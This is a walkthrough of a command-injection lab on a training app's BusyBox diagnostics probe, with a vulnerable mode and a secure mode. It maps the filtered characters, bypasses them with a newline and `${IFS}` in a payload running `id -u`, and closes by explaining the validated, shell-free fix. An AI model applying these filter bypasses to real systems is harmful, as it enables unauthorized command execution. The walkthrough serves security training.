# Walkthrough — Edge gateway probe: POSIX sh newlines and IFS on BusyBox

**Account:** `marcus.chen` (Operator) · **Feature:** Monitoring → Diagnostics (probe: Pune branch edge gateway) · **Worker:** `edge-gw-probe-01` (Alpine, BusyBox ash, no Bash)

## 1. Baseline

1. Open **Monitoring → Diagnostics**, select the **Pune branch edge gateway** probe, tool **Ping**,
   target `edge-gw-pnq.nexaops.internal`. The output is BusyBox `ping`'s (`PING … 56 data bytes`), which
   differs from the core probe's iputils output, so you are on another platform.

## 2. Map the filter

2. Each of these is refused with *"Target contains invalid characters."*: `127.0.0.1;id`, `127.0.0.1&&id`,
   `127.0.0.1|id`, `$(id)`, `` `id` ``, `127.0.0.1 id` (space), `127.0.0.1>x`.
   Blocked: `` ; & | ` ( ) < > ``, space and tab. Not blocked: **newline**, `$`, `{`, `}`.

## 3. Choose a payload for this shell

- **Separator:** in POSIX `sh` a newline terminates a command exactly like `;`.
- **Space:** `${IFS}` expands to space/tab/newline. Used unquoted, the expansion is field-split, so
  `id${IFS}-u` becomes the two words `id` and `-u`.
- **Not available:** `{id,-u}` brace expansion is Bash-only. BusyBox ash runs it as a command named
  `{id,-u}` and reports `not found`. (BusyBox ash does support `$'…'` quoting, unlike dash, but you do not need it here.)

## 4. Send the newline

A browser text field cannot submit a raw newline. Use a proxy or `curl`:

**Proxy:** intercept the diagnostics POST and set the body parameter to:

```
target=127.0.0.1%0aid${IFS}-u
```

(`%0a` is the URL encoding of a line feed. Keep the other fields, including `csrf_token` and `probe=edge`.)

**DevTools alternative:** in the Elements panel, change the target `<input>` into a `<textarea>` (or paste
into it with a newline using the console:
`document.querySelector('[name=target]').value = '127.0.0.1\nid${IFS}-u'`), then submit.

The worker runs:

```
ping -c 2 -W 2 127.0.0.1
id${IFS}-u
```

and the result panel ends with `10001`, the numeric uid. The lab is solved.

## How completion is detected

`id` on the edge image is an audit wrapper around the BusyBox applet. The lab is solved when it records
`id` with the `-u` argument during `diagnostics.run` in vulnerable mode. The argument proves the
whitespace restriction was bypassed.

## Try it in secure mode

Switch to **Secure** and replay the request: *"Enter a valid host name or IP address."* A normal host
still works.

## Why the fix works

The secure implementation accepts only a full-match IP address or host name. A newline can never be
part of either, and `re.fullmatch` (unlike `re.match` or `^…$`) cannot be fooled by a trailing newline.
It then runs `["ping", "-c", n, "-W", "2", target]` without a shell.
